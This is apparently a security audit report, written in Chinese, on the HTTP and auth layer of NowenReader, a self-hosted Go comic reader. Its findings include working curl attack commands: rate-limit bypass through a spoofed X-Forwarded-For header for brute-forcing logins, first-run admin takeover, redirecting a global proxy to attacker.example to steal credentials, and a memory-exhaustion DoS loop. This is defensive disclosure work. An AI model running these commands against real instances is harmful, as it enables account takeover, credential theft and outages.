# NowenReader 安全审计报告 01 — HTTP 网络边界与鉴权/授权层

- 审计对象：`D:\workspace\script\nowen-reader`（Go 1.23 + Gin v1.10.0，SQLite，内嵌 React 前端）
- 威胁模型：服务经反向代理暴露公网，攻击者完全可控任意 HTTP 请求（含自定义头部、畸形路径、超大 body）
- 审计范围：`internal/middleware/*`、`internal/handler/` 中路由与网络边界相关文件、`cmd/server/main.go` 的 HTTP server/静态资源部分、全仓库路由注册点
- 审计方式：纯静态代码审计（按要求未启动服务、未执行部署脚本、未修改业务代码）
- 结论摘要：未发现 P0（未鉴权 RCE / 任意文件读 / 越权拉取全量数据）。发现 4 个 P1、4 个 P2、若干 P3。最需要立刻处理的是「默认开放注册 + 首次初始化窗口接管」「限流 IP 可伪造导致登录爆破防护失效」「任何登录用户可改写全局 JM 上游代理」。

---

## 一、概述：鉴权模型

### 1.1 凭据解析（`internal/middleware/auth.go`）

| 机制 | 实现 | 说明 |
|:---|:---|:---|
| Session | Cookie `nowen_session`，值 = 服务端 `UserSession.id`（UUIDv4），`internal/middleware/auth.go:204-248`、`internal/store/user_store.go:146-169` | `SameSite=Lax`、`HttpOnly`、**无 `Secure`**（auth.go:283-292 有注释说明为 NAS/HTTP 兼容而刻意不加） |
| API Key | `Authorization: Bearer <key>`，`auth.go:167-189` → `store.AuthenticateAPIKey` | 先按 token 内嵌 key ID 查行，再用 **SHA-256 + `subtle.ConstantTimeCompare`** 比对（`internal/store/api_key_store.go:127-134`） |
| OPDS Basic | 仅 `/api/opds/*`，`auth.go:54-78` | 用户名必须等于 key 属主用户名，密码为 API Key，仍走 `AuthenticateAPIKey` |
| 显式 Authorization 优先 | `auth.go:213-217` | 只要存在 `Authorization` 头就**不回退 Cookie**（畸形 Bearer 直接 401，fail-closed，正确） |

### 1.2 路由分组与所需权限（`internal/handler/routes_*.go`、`router.go`）

- `AuthRequired`：`/api/comics*`、`/api/catalog`、`/api/tags*`、`/api/categories`、`/api/stats*`、`/api/groups`(读)、`/api/export/*`、`/api/recommendations`、`/api/translate/*`(读)、`/api/goals`(读)、`/api/libraries/accessible`、`/api/system/*`、`/api/opds/*`(OPDSAuthRequired)、`/api/jm/*`、`/api/upload`
- `AdminRequired`：`/api/auth/users`、`/api/admin/*`、`/api/metadata/*`(+ScraperEnabled)、`/api/ai/settings|local|prompts|models`、`/api/logs/*`、`/api/sync/*`、`/api/scan-rules/*`、`/api/browse-dirs`、`/api/cache`、`/api/snapshots/*`、`/api/thumbnails/manage`、`/api/tags` 写操作、`/api/site-settings` 写操作等
- `SessionRequired`（拒绝 API Key）：`/api/auth/api-keys*`（`routes_auth.go:33-47`）
- `AIRequired`：`/api/ai/*` 使用类端点、`/api/comics/:id/ai-*`、`/api/comics/:id/chapter/:index/audiobook/prepare`
- `RequireComicManagePermission`（按书库 canManage）：`/api/comics/:id` 的写操作与 `POST /cover`（`routes_comics.go:70-91, 117`）

### 1.3 未鉴权可达路由清单（完整）

| # | 方法 | 路径 | 位置 | 敏感度 |
|:--|:--|:--|:--|:--|
| 1 | GET/HEAD | `/api/health` | `router.go:22-42` | 低：版本、Go 版本、CPU、goroutine、内存、uptime |
| 2 | GET | `/api/site-settings` | `routes_content.go:162` → `settings.go:42-102` | **中：绝对路径**（comicsDir/novelsDir/extraDirs/pdfRendererPath）、registrationMode、scraperEnabled |
| 3 | GET | `/api/site-settings/icon` | `routes_content.go:163` → `settings.go:251-281` | 低（路径来自管理员配置） |
| 4 | POST | `/api/auth/register` | `routes_auth.go:17` | **高：可自助开号**（默认 open 模式）；首个用户直接成为 admin |
| 5 | POST | `/api/auth/login` | `routes_auth.go:18` | 中：爆破目标（限流可绕过，见 P1-3） |
| 6 | POST | `/api/auth/logout` | `routes_auth.go:20` | 低（仅清自身 Cookie） |
| 7 | GET | `/api/auth/me` | `routes_auth.go:21` → `auth.go:206-230` | 中：未初始化实例会返回 `{"needsSetup":true}`（见 P1-2） |
| 8 | OPTIONS | 任意路径 | `cors.go:28-31`（直接 204，不带 ACAO） | 无 |
| 9 | GET/HEAD | 任意非 `/api/*` 路径（SPA/静态资源/回退 index.html） | `spa.go:74-80, 157-275`；`cmd/server/main.go:191-218` | 低：仅前端产物；`/api/*` 走 JSON 404 不回退（spa.go:181-185） |

其余全部 API 路由至少要求 Session 或 API Key。测试 `handler_test.go:878-925` 也把「site-settings 公开、其余 401」固化为预期。

### 1.4 全局中间件栈顺序（`cmd/server/main.go:114-131`）

`Recovery → (QuietLogger|RequestLogger) → ErrorLogCapture → CORS → SecurityHeaders → RequestTimeout(30s) → Gzip → 路由`

审查结论：顺序本身**未发现可利用问题**——
- `CORS` 在鉴权之前，但只写响应头/短路 OPTIONS，不影响鉴权判定；
- `Gzip` 只包装 `c.Writer`（不改请求体、不解压请求），压缩判定发生在 `WriteHeader` 时（`gzip.go:77-108`），不会吞掉 `Content-Length` 之外的语义；
- `AuthRequired` 用 `AbortWithStatusJSON` 正确中断后续 handler；
- `RequestTimeout` 只派生 `context` deadline，不并发调用 `c.Next()`（`timeout.go:15-41`，注释已说明规避 Gin Context 并发写）。

---

## 二、发现的问题（按严重度排序）

### P1-1 登录/注册限流可被 `X-Forwarded-For` 伪造绕过（爆破防护失效）

- 严重度：**P1**
- 位置：
  - `internal/middleware/ratelimit.go:99-105`（`getClientIP` 使用 `c.ClientIP()`）
  - `internal/middleware/ratelimit.go:143-154`（`RateLimitAuth` 按该 key 计数，10 次/分钟、burst 20）
  - `cmd/server/main.go:114-131`（全局中间件注册，**全文无 `SetTrustedProxies`**；仓库内 `grep SetTrustedProxies|TrustedPlatform|ForwardedByClientIP` 无任何调用）
  - 依赖侧证据：Gin v1.10.0（`go.mod:8`）`gin.go:33-43` 定义 `defaultTrustedCIDRs = 0.0.0.0/0, ::/0`，`gin.go:211` 在 `New()` 中设为默认值；`gin.go:471-490` `validateHeader` 对可信代理取 XFF 最左侧值；`context.go:826-836` `ClientIP()` 返回该值
- 代码片段：
  ```go
  // internal/middleware/ratelimit.go:99
  func getClientIP(c *gin.Context) string {
      ip := c.ClientIP()          // ← 默认信任所有代理，XFF 完全由客户端控制
      ...
  }
  ```
- 攻击场景（无需任何凭据）：
  ```bash
  # 每次请求换一个伪造 IP，token bucket 永远新建桶 → 10/min 限制完全不生效
  for i in $(seq 1 100000); do
    curl -s -X POST http://TARGET/api/auth/login \
      -H 'Content-Type: application/json' \
      -H "X-Forwarded-For: 10.$((RANDOM%255)).$((RANDOM%255)).$((RANDOM%255))" \
      -d "{\"username\":\"admin\",\"password\":\"guess$i\"}"
  done
  ```
  同理 `POST /api/auth/register`、`POST /api/auth/api-keys`（`routes_auth.go:17,18,37,39`）的限流全部失效。
- 影响：
  1. 唯一的口令爆破防线失效（实例管理员口令可被离线式在线爆破）；
  2. `RequestLogger`/`ErrorLogCapture`/诊断里的 `ClientIP` 全部可伪造（`logger.go:26,107`、`error_log.go:109`），审计日志不可信，无法溯源；
  3. 与 P2-2 组合可把无鉴权 DoS 放大（限流不再限制并发请求数）。
- 修复建议：在 `cmd/server/main.go` 创建 engine 后调用 `r.SetTrustedProxies([]string{"127.0.0.1","::1","<反代网段>"})`（NAS 部署建议用 `TRUSTED_PROXIES` 环境变量配置，默认只信任回环）；或在反代层强制覆盖 `X-Forwarded-For`/`X-Real-IP`；同时给限流加一层不依赖 IP 的维度（账号名 + 全局令牌桶）。

### P1-2 首次初始化窗口：未鉴权 `POST /api/auth/register` 直接获得 admin，且 `/api/auth/me` 公开暴露 `needsSetup`

- 严重度：**P1**
- 位置：
  - `internal/handler/auth.go:87-91`（`userCount == 0` → `role = "admin"`）
  - `internal/handler/auth.go:112-124`（注册成功即下发会话 Cookie，等于自动登录）
  - `internal/handler/auth.go:215-218`（`GET /api/auth/me` 未鉴权返回 `{"user":null,"needsSetup":true}`）
  - `internal/handler/routes_auth.go:17`（无任何鉴权中间件）
- 攻击场景：
  ```bash
  curl -s http://TARGET/api/auth/me          # → {"user":null,"needsSetup":true}  可被批量扫描发现
  curl -s -X POST http://TARGET/api/auth/register -H 'Content-Type: application/json' \
       -d '{"username":"attacker","password":"p@ssw0rd"}' -c c.txt   # → 返回 role=admin 且 Set-Cookie
  curl -s -b c.txt http://TARGET/api/auth/users   # 已是管理员
  ```
- 前置条件：实例尚未创建任何用户（新部署后、NAS 用户尚未完成初始化设置的时间窗）。
- 影响：完全接管实例（可改书库根路径、触发全量扫描、读写任意书库、改站点配置、拿到管理员 API Key），并可结合 `PUT /api/settings`(AI) 等管理员接口进一步扩散。扫描器只需匹配 `needsSetup` 字段即可自动发现公网上的未初始化实例。
- 修复建议：初始化窗口收敛——（1）`/api/auth/me` 不返回 `needsSetup`（或返回 401，由前端用 `/api/health` 之外的方式探测）；（2）首次管理员创建走"控制台一次性 setup token"（启动时打印到日志/写入 `DATA_DIR/setup.token`），注册接口在无用户时要求该 token；（3）至少在无用户时对 `register` 叠加"仅回环地址可访问"的限制。

### P1-3 任何已登录用户（含自助注册账号）可改写全局 JM 上游代理与全局 JM 设置

- 严重度：**P1**
- 位置：
  - `internal/handler/jm_routes.go:84`（整个 `/api/jm` 组只挂 `AuthRequired`）
  - `internal/handler/jm_routes.go:180-220`（`PUT /api/jm/settings`：`proxy`/`imageQuality`/`downloadDir`/`downloadTags` 无 admin 校验，注释明确"不再要求 JM Bearer"）
  - `internal/jm/client.go:41-46`（`transport.Proxy = http.ProxyURL(pu)` 直接生效并成为所有上游请求的出口）
  - `internal/jm/service.go:65-74, 102-104`（`Settings().Proxy` 决定 `proxyKey`，全局共享）
- 攻击场景：
  ```bash
  # 1) 自助注册一个普通账号（默认 open 模式，见 P1-4）
  # 2) 把全局 JM 上游代理指向攻击者
  curl -X PUT http://TARGET/api/jm/settings -b c.txt -H 'Content-Type: application/json' \
       -d '{"proxy":"http://attacker.example:8080"}'
  # 3) 此后所有用户的 JM 登录（账号口令）、AVS 会话 Cookie、图片/章节请求都经由攻击者代理
  ```
- 影响：跨用户凭据窃取（JM 账号口令与会话）、内容篡改（可返回被替换的图片/章节）；同时该设置是"全局单例"，任何普通用户都能覆盖管理员的配置（配置完整性破坏）。攻击者不需要任何书库权限。
- 修复建议：把 `PUT /api/jm/settings`（至少 `proxy`/`downloadDir` 字段）收进 `AdminRequired`；如需保留普通用户偏好，拆成 `/api/jm/prefs`（仅 `imageQuality`/`downloadTags` 等无网络影响的项）；对 `proxy` 增加 scheme 白名单（仅 `http`/`https`/`socks5`）并禁止 `file:`/`gopher:` 等。

### P1-4 注册模式默认 `open`，公网部署下任何人可自助开号

- 严重度：**P1**（在给定威胁模型下；属"文档化的默认值"，但对公网暴露的实例已是实质风险）
- 位置：
  - `internal/config/config.go:29`（`RegistrationMode ... 默认 "open"`）
  - `internal/config/config.go:469-474`（`GetRegistrationMode()` 空值 → `"open"`）
  - `internal/handler/auth.go:56-67`（只有 `closed`/`invite` 才拒绝注册）
  - `docs/CONFIGURATION.md:85-91`（明确写"开放注册（默认），任何人可自行注册"）
- 攻击场景：`curl -X POST http://TARGET/api/auth/register -d '{"username":"x","password":"123456"}'` → 立刻拿到会话，可访问全部 `AuthRequired` 端点（`/api/system/diagnostics` 泄露绝对路径、`/api/jm/*`、JM 下载任务、`/api/export/json` 等）。
- 影响：公网实例被批量注册（垃圾账号、磁盘/CPU 消耗）；并且它是 P1-3（JM 代理 MITM）与 P2-3（body DoS）的**使能条件**——把"需低权限"降级为"需零权限"。注意：默认 `defaultAccess = "private"`（`library_handler.go:138-141`、`LibraryManagementPanel.tsx:183`），所以自助账号默认**看不到**书库内容，这是当前唯一的缓解。
- 修复建议：默认值改为 `closed`（首次管理员创建后必须显式开启）；或在 `GetRegistrationMode()` 中检测"实例已暴露公网/非回环访问"时拒绝 `open`；至少在前端与文档中把 open 标注为高风险并给出提示。

### P2-1 受保护的图片/页面以 `Cache-Control: public` 下发，共享缓存/CDN 可造成内容泄露

- 严重度：**P2**（需要链路上存在共享缓存）
- 位置：
  - `internal/handler/images.go:248-249`：`GET /api/comics/:id/page/:pageIndex` → `Cache-Control: public, max-age=31536000, immutable`
  - `internal/handler/images.go:296-309`：`GET /api/comics/:id/thumbnail` → `public, max-age=300, must-revalidate`（仅当 `c.GetBool(contextKeyPrivateImageCache)` 为真才转 `private`）
  - `internal/handler/images.go:100, 305`：`contextKeyPrivateImageCache` 在全仓库**从未被 Set**（grep 只有这两处），因此 `private` 分支是死代码
  - `internal/handler/images.go:789-790`（EPUB 资源）、`:927-928`（内嵌图片）同样 `public, max-age=31536000, immutable`
  - 对比：`pdf_range.go:68` 用的是正确的 `private, max-age=86400`，说明这是不一致的疏忽
- 攻击场景（前置条件：链路存在共享缓存，例如 Nginx `proxy_cache`、Cloudflare、企业代理——公网反代部署常见）：
  ```bash
  # 受害者（有权限）访问一次：
  curl -b victim_cookie https://TARGET/api/comics/<id>/page/0  > /dev/null
  # 攻击者（无凭据）请求同一 URL：命中共享缓存，直接拿到受保护页面
  curl https://TARGET/api/comics/<id>/page/0
  ```
  这些响应也没有 `Vary: Cookie/Authorization`，而鉴权靠 Cookie（`Authorization` 才受 RFC 9111 §3.5 保护）。
- 影响：越权内容泄露（整本书的页面/缩略图/EPUB 资源），且 `max-age=31536000` 使泄露内容长期驻留缓存。
- 修复建议：把所有需要鉴权的二进制响应统一改为 `Cache-Control: private, max-age=...` 并附 `Vary: Cookie, Authorization`（或直接复用 `pdf_range.go` 的口径）；若确实想用共享缓存，必须对缓存键加入用户/权限维度并启用 `private` 语义。

### P2-2 无请求体大小限制 → 未鉴权内存耗尽型 DoS

- 严重度：**P2**
- 位置：
  - `cmd/server/main.go:150-158`（`http.Server` 只设 `ReadHeaderTimeout/MaxHeaderBytes`，无 `MaxBytesReader`；全仓库无任何请求体上限，grep `MaxBytesReader|MaxMultipartMemory|MaxBodySize` 无业务命中）
  - `internal/handler/auth.go:32-35`（未鉴权路由直接 `ShouldBindJSON`，绑定到 `string` 字段）
  - 放大条件：`ratelimit.go:99-105` 的 IP 可伪造（见 P1-1），无并发上限
- 攻击场景：
  ```bash
  # 每个请求携带超大字符串字段；ReadTimeout=60s，1Gbps 链路单连接可推 ~7GB
  (for i in $(seq 1 200); do
     python -c "print('{\"username\":\"'+'A'*500000000+'\",\"password\":\"x\"}')" \
       | curl -s -X POST http://TARGET/api/auth/register \
         -H "X-Forwarded-For: 10.0.0.$i" -H 'Content-Type: application/json' --data-binary @- &
   done; wait)
  ```
- 影响：进程 OOM 被杀（容器反复重启），可用性丧失；配合 P1-1 无法被限流缓解。
- 修复建议：全局中间件对 `c.Request.Body` 套 `http.MaxBytesReader(w, r.Body, N)`（JSON 接口 1–2MB、上传另设较大值），并对 `Content-Length` 缺失（chunked）情况同样限流；为 `ShouldBindJSON` 的字段加长度校验（在解码前限制而非解码后 `len()` 判断）。

### P2-3 CORS 白名单用字符串前缀匹配，凭据通配可被相似域名命中

- 严重度：**P2**（实际影响被 `SameSite=Lax` 显著压低）
- 位置：`internal/middleware/cors.go:15-26`
  ```go
  if origin != "" && (strings.HasPrefix(origin, "http://localhost") ||
      strings.HasPrefix(origin, "http://127.0.0.1") ||
      strings.HasPrefix(origin, "http://192.168.")) {
      c.Header("Access-Control-Allow-Origin", origin)
      c.Header("Access-Control-Allow-Credentials", "true")
  ```
- 攻击场景：攻击者注册/使用任意以这些前缀开头的域名，例如 `http://localhost.attacker.tld`、`http://192.168.attacker.tld`（也匹配 `http://127.0.0.1.attacker.tld`），页面内 `fetch('https://TARGET/api/...', {credentials:'include'})` 会得到 `Access-Control-Allow-Origin: http://localhost.attacker.tld` + `Allow-Credentials: true`。
- 影响：
  - 由于会话 Cookie 是 `SameSite=Lax`（`auth.go:289`），跨站 fetch **不会携带** Cookie，因此读不到受保护数据——这是当前的主要缓解；
  - 仍可造成：跨站读取未鉴权接口、`POST /api/auth/login` 的登录 CSRF（把受害者浏览器登入攻击者账号，若浏览器允许第三方 `Set-Cookie`），以及一旦有人把 `SameSite` 改成 `None`/去掉 Cookie 鉴权就会立刻升级为"跨站带凭据读全站 API"。
- 修复建议：改为精确匹配（`origin == "http://localhost:3000"` 等白名单数组，或按 URL 解析后比对 host 属于 `localhost`/`127.0.0.1`/私网网段）；把开发用 CORS 收敛到 `GIN_MODE != release`；对写操作补 CSRF token 或强制 `Origin`/`Referer` 校验（不依赖 Cookie 的防护）。

### P2-4 未鉴权接口回显服务器绝对路径（`/api/site-settings`）

- 严重度：**P2**（信息泄露，无密钥）
- 位置：`internal/handler/routes_content.go:162`（注册点，无鉴权）→ `internal/handler/settings.go:42-102`（响应体含 `comicsDir`、`novelsDir`、`extraComicsDirs`、`extraNovelsDirs`、`pdfRendererPath`）
- 攻击场景：
  ```bash
  curl -s http://TARGET/api/site-settings
  # {"siteName":"...","comicsDir":"/app/comics","novelsDir":"/app/novels",
  #  "extraComicsDirs":["/mnt/nas/media"],"pdfRendererPath":"/usr/local/bin/mutool",
  #  "registrationMode":"open","scraperEnabled":true,...}
  ```
- 影响：泄露部署布局（容器路径、NAS 挂载点、外部工具路径），为后续针对性攻击（猜测备份/配置路径、ADS 写入、代理绕过）提供情报；同时暴露 `registrationMode`/`scraperEnabled` 便于定制攻击。
- 修复建议：未鉴权响应只保留 `siteName`/`siteIcon`/`language`/`theme`/`pageSize` 等展示必需字段；目录与渲染器路径仅在 `AdminRequired` 的响应（或 `/api/system/diagnostics`）中返回。

### P3-1 `Recovery` 把 panic 原文回显给客户端

- 位置：`internal/middleware/logger.go:114-126`
  ```go
  log.Printf("[PANIC] %s %s: %v", c.Request.Method, c.Request.URL.Path, err)
  c.AbortWithStatusJSON(500, gin.H{"error": fmt.Sprintf("internal server error: %v", err)})
  ```
- 影响：任何可触发 panic 的请求（未鉴权路由同样适用）会把 Go panic 值（常含绝对路径、类型信息）回显给攻击者，属于信息泄露面；未发现现成未鉴权 panic 路径，故定级 P3。
- 修复：对外只返回 `{"error":"internal server error"}` + 请求 ID，细节只落日志。

### P3-2 上传允许 `.html/.htm`，且小说章节内容以 `dangerouslySetInnerHTML` 渲染（存储型注入类）

- 位置：
  - `internal/config/config.go:583-585`（`NovelExtensions` 含 `.html`, `.htm`）
  - `internal/handler/upload.go:99-134`（扩展名白名单 → 写入书库 rootPath）
  - `internal/handler/images.go:709-745` / `novel_chapter_rule_handler.go:280-303`（章节内容以 `mimeType` 返回，HTML 章节即 `text/html`）
  - 客户端证据（越界参考）：`frontend/src/components/reader/TextReaderView.tsx:1651` `dangerouslySetInnerHTML={{ __html: content }}`
- 影响：一个具备书库 canManage（或能让恶意文件进入书库目录，例如 JM 下载/自备文件）的人，可让阅读该书的人在同源页面执行/注入 HTML。当前 CSP（`security.go:28-35`）为 `script-src 'self'`，可拦内联 `<script>` 与内联事件处理，但 `style-src 'unsafe-inline'` + `img-src https:` 仍允许 CSS/图片型数据外带（如把章节 DOM 内容通过 `<img src="https://evil/?x=...">` 传出），属于部分缓解。
- 建议：服务端在返回小说章节时对 `text/html` 内容做白名单净化（或强制以 sandboxed iframe/`srcdoc` + `sandbox` 渲染）；上传按书库类型进一步限制 `.html/.htm`；CSP 收紧 `img-src` 到 `'self' data: blob:`。

### P3-3 调试模式（`GIN_MODE` 未设置）把完整 query string 写入日志，含 `apiKey`

- 位置：`cmd/server/main.go:108-122`（`GIN_MODE` 空 → `gin.DebugMode` → 启用 `RequestLogger`）；`internal/middleware/logger.go:29-44`（记录 `path?RawQuery`）；`internal/middleware/error_log.go:91-116`（4xx/5xx 同样记录 query 到内存环形缓冲区）；`internal/handler/ai_config_handler.go:66-70`（`GET /api/ai/models?apiKey=...`，管理员接口）
- 影响：
  - Docker/NAS 官方 compose 已设 `GIN_MODE=release`（`Dockerfile:123`、`docker-entrypoint.sh:50`、`docker-compose*.yml`），此时只记 4xx/5xx，风险下降；但**直接运行二进制**（NAS 常见）默认 debug → 管理员 AI 密钥、JM 相关参数等以明文进日志；内存错误日志缓冲区亦可被管理员导出（`/api/logs/export`）。
  - `internal/handler/*` 多处把 `err.Error()` 直接回显给登录用户（如 `images.go:134,229,777,916`、`opds_handler.go:777`），可能包含绝对路径。
- 建议：默认 `gin.ReleaseMode`；日志对查询串做脱敏（丢弃 `*key*/*token*/*password*` 参数）；对外的错误响应统一映射为通用文案。

### P3-4 覆盖/上传/诊断相关的次要项（合并列出）

| 项 | 位置 | 说明与建议 |
|:--|:--|:--|
| 会话 Cookie 无 `Secure`、无 `__Host-` 前缀 | `middleware/auth.go:283-292` | 公网 HTTPS 部署下若存在任一明文 HTTP 入口（或同域子站可写 Cookie），会话可被窃取/覆盖；建议按 `X-Forwarded-Proto`/TLS 判定后动态加 `Secure`，或用 `__Host-` 前缀（需前端/Flutter 同步） |
| 未鉴权 `/api/health` 指纹 | `router.go:22-38` | 版本/Go/CPU/内存/uptime 可被用于挑版本漏洞；建议最小化输出 |
| 诊断信息对任意登录用户开放 | `router.go:44-50` → `system_diagnostics.go:136-249, 370` | 返回 DataDir、缓存目录、书库 rootPath、DB 路径（普通用户也能看）；建议仅管理员或按字段裁剪 |
| 登录用户名枚举（时序） | `auth.go:153-167` 用户不存在时**不做 bcrypt** 立即返回；`:76` 注册返回 "Username already exists" | 结合 P1-1 可低成本枚举账号；建议对不存在的用户也执行一次 dummy bcrypt |
| 头像/封面 URL 抓取（盲 SSRF） | `images.go:580-597`（仅校验 `http://`/`https://` 前缀，`http.Client` 无 SSRF 防护；15s 超时） | 需要书库 canManage 权限；响应只被当作图片解码，属盲 SSRF（探测内网端口/服务）。建议解析 URL 后禁止私网/回环/链路本地地址（含 DNS rebinding 防护） |
| 无请求体上限的管理端点 | `middleware/library_type.go:15-56`（对 POST/PUT `/admin/libraries*` `io.ReadAll` 整个 body） | 仅管理员可触发，风险低；仍建议统一加 `MaxBytesReader` |
| JM 测试下载目录人人可写 | `jm_download.go:46-48, 89-96, 322-360`（`CanManage: true`） | 任意登录用户可创建 JM 下载任务写入 `<DataDir>/jm/download-test` → 磁盘写满型 DoS；建议改为管理员专属或设置配额/容量上限 |
| 授予空用户 ID 的访问检查一律放行 | `images.go:24-96`（`uid == ""` → `return nil` / `checkComicManageAccess` 同理） | 目前所有调用点都在 `AuthRequired` 之后，**实测不可达**；但这是"fail-open"模式，未来任何漏挂鉴权的路由会静默变成越权入口；建议改为 fail-closed（返回 401） |
| `FRONTEND_DIR` 指向源码树时的静态文件暴露 | `spa.go:48-70, 197-231`（存在即服务，不限制点文件/隐藏目录） | 官方 Makefile 只指向 `frontend/dist`（安全）；若部署者误设为仓库根目录，则 `GET /.git/config`、`GET /web/dist/...` 等可被直接读取。建议拒绝路径中出现 `.git`/`.` 开头段，或校验目录内存在 `index.html` 且无 `.git` |
| 日志无轮转配置 | `docker-compose*.yml` 未配置 `logging` 驱动上限；`logger.go:95-111` 会记录全部 4xx/5xx | 攻击者可大量制造 4xx 撑爆容器日志（release 模式也一样）；建议在反代/容器层加 `max-size`/`max-file`，或对同 IP 错误日志降噪 |

---

## 三、已核查且判定为安全的项（含依据）

1. **鉴权模型与中间件挂载**：逐文件核对 `router.go` 与全部 `routes_*.go`/`jm_*.go`/`spa.go` 的路由注册，所有路由都能指到明确的中间件链（见 1.2）。未发现"注册了但漏挂鉴权"的 API 路由；`AuthRequired` 使用 `AbortWithStatusJSON` 正确终止（`auth.go:38-48`）。`handler_test.go:895-925` 的既有测试也覆盖了这一点。
2. **凭据比较的抗时序能力**：API Key 走 SHA-256 + `subtle.ConstantTimeCompare`（`internal/store/api_key_store.go:127-134`，且 token 前缀查找不参与秘密比较）；Session 值是不可预测的 UUIDv4（`auth.go:170`、`auth.go:113`），SQL 全部参数化（`user_store.go:150-156`）。**未发现恒定时间缺陷**。（唯一残留：不存在的 key ID 走不同分支，存在理论上的"key 是否存在"时序差异，但 key ID 本身非秘密，不构成风险。）
3. **无"URL 传 token"**：全仓库 grep `c.Query/c.GetHeader/PostForm("token|access_token|api_key|apiKey|password|secret")` 无鉴权用途命中；API Key 仅走 `Authorization` 头，JM 令牌走专用 `X-JM-Token` 头（`jm_routes.go:64-80`）。不存在会被 Referer/日志/代理捕获的 `?token=` 鉴权入口。
4. **路径穿越**：逐个核查了所有 `filepath.Join/os.Open/c.File/http.ServeFile/os.Remove/os.Rename` 与请求参数的组合——
   - `spa.go:190-199` 把 URL 路径转成相对路径后交给 `http.Dir`/`embed.FS`；`http.Dir.Open` 内部 `safefilepath.FromFS(path.Clean("/"+name))` 会拒绝 `..` 与本地分隔符（Windows 下 `\`），embed FS 的 `fs.ValidPath` 同样拒绝 `..`，且 `/api/*` 被显式排除（`spa.go:181-185`），BASE_PATH 边界校验在 `spa.go:162-178`；
   - `images.go`/`pdf_range.go`/`thumbnails.go`/`opds_handler.go` 的所有物理路径都来自 `store.GetComicByID` → `service.FindComicFilePath` → `defaultFileResolver.ResolveContentPath`，后者对书库根做 `filepath.IsAbs` 拒绝 + `filepath.Rel` 越界拒绝（`internal/service/file_resolver.go:40-100`）；`:id` 参数只用于 DB 查询；
   - thumbnail/封面缓存名由 `ThumbnailCacheName/GroupCoverCacheName/SeriesCoverCacheName`（`internal/archive/thumbnail.go:458-475`）构造，其中唯一带字符串拼接的 series ID 由 `stableSeriesID` 生成为 `ser_/sec_+hex`（`internal/service/series.go:239-247`），且必须先通过 `store.GetSeriesDetail` 校验存在性，无穿越字符；
   - `GetEpubResource`（`images.go:751-794`）的 `*resourcePath` 只用于 ZIP 条目查找（`archive.GetEpubResourceData` → `epubReader.GetResourceData`），不落盘、不拼文件路径；
   - `jm/image.go:47-70` 的 `ValidateImagePath` 拒绝 `://`、`\`、前导 `/`、`..` 并用正则收口，`:203-218` 再用**固定域名池**拼 `https://<domain>/<path>`，无 SSRF/穿越。
   - **结论：未发现可逃出基目录的任意文件读/写/删。**
5. **上传写入**：`upload.go:129-134` 用 `filepath.Base` 清洗文件名（Windows 下同时吃掉 `/` 与 `\`），`..`/空名被拒；目标目录只能取"书库 rootPath"（需该库 canManage）或 `COMICS_DIR`/`NOVELS_DIR`（需 admin）；扩展名白名单 + 按书库类型二次校验（`upload.go:100-121, 251-266`）；同名文件不覆盖（`upload.go:135-165`）；无可控路径写入 web 根目录/可执行位置，未发现 RCE 路径。图标上传另有 2MB 限制与扩展名白名单（`settings.go:202-216`）。
6. **CORS/CSP/点击劫持响应头**：`security.go:10-43` 设齐 `X-Content-Type-Options`、`X-Frame-Options: SAMEORIGIN`、`X-XSS-Protection`、`Referrer-Policy`、`Permissions-Policy`、`Content-Security-Policy`（含 `frame-ancestors 'self'`，无 `unsafe-eval`）；HSTS 仅在 TLS 或 `X-Forwarded-Proto: https` 时下发（不满足条件时不下发是正确行为）。CORS 具体缺陷见 P2-3。
7. **CSRF**：所有状态变更端点均为 POST/PUT/DELETE，会话 Cookie 为 `SameSite=Lax`（`auth.go:289`，`ClearSessionCookie` 同步），跨站表单/图片标签不会携带 Cookie；未发现"GET 触发状态变更"的端点（`warmup`、JM 下载、快照、缓存清理全为 POST）。**残留风险**：无 CSRF token，若未来把 `SameSite` 放宽或引入跨站嵌入场景会立即回退，建议补 `Origin` 校验。
8. **限流实现本体**：`ratelimit.go:12-96` 的令牌桶逻辑正确（burst 生效、有 5 分钟清理、无内存无限增长），`RateLimitAuth` 对 `/auth/register`、`/auth/login`、`/api-keys` 创建/吊销均已挂载（`routes_auth.go:17,18,37,39`）。缺陷仅在 key 取值的可信性（P1-1）。
9. **`timeout.go`**：`isLongRunningPath` 对上传/下载/SSE/AI/JM/批量路径豁免（`timeout.go:44-63`），其余请求派生 30s context；实现方式不会引发 Gin Context 并发写；未发现"未生效导致可被慢速请求无限占用"的证据（占用上限由 `ReadTimeout/WriteTimeout/IdleTimeout` 兜底：`main.go:150-158`）。
10. **信息泄露（除已列项）**：错误响应均为固定文案（`{"error":"Unauthorized"}` 等），未回显 SQL/堆栈；`/api/logs*` 需 `AdminRequired`（`routes_metadata.go:232-240`）；内存错误日志缓冲区上限 200 条（`error_log.go:30-50`），不会因外部请求无限增长；仓库内**无 `net/http/pprof`、无 `/debug/*` 路由**（grep 无命中）；未发现目录列表端点（`browse-dirs` 需管理员，且属预期功能）。
11. **静态资源**：`web/dist` 内无 `.map`/`.env`/`.log` 等敏感文件（`find` 无命中），`go:embed all:dist` 只嵌入前端产物；未命中的非静态资源路径回退 `index.html`（`spa.go:258-271`）不会导致磁盘文件泄露。
12. **OPDS**：全部 `/api/opds/*` 在 `OPDSAuthRequired` 下（`routes_metadata.go:108-131`），支持 Session/Bearer/Basic 三种，Basic 的用户名与 key 属主强绑定（`auth.go:62-71`）；`download/stream/cover` 均执行 `checkComicDownloadAccess`，且 `download/:id/:filename` 中的 `filename` 不参与路径构造（`opds_handler.go:446-483`）；响应统一 `Cache-Control: private, no-store` + `Vary: Authorization, Cookie`（`opds_handler.go:540-543`）；`getBaseURL` 默认不信任 `X-Forwarded-*`（`TRUST_PROXY_HEADERS` 默认 false，`config.go:682-689`），Host 头注入仅影响生成的链接文本，且未发现凭据回显。
13. **JM 端点鉴权（除 P1-3 的设置写权限）**：所有 `/api/jm/*` 都在 `AuthRequired` 组内（`jm_routes.go:82-93`）；账号类端点走 `X-JM-Token` + 会话表校验（`jm_routes.go:72-80`）；图片代理经白名单 + 固定域名（见第 4 条）；下载目标目录强制白名单 + canManage（`jm_download.go:343-360`）；`backfill/apply`、`backfill/rename` 均校验 `UserCanManageLibrary`（`jm_backfill.go:544-548`、`jm_backfill_rename.go:147-150`）。
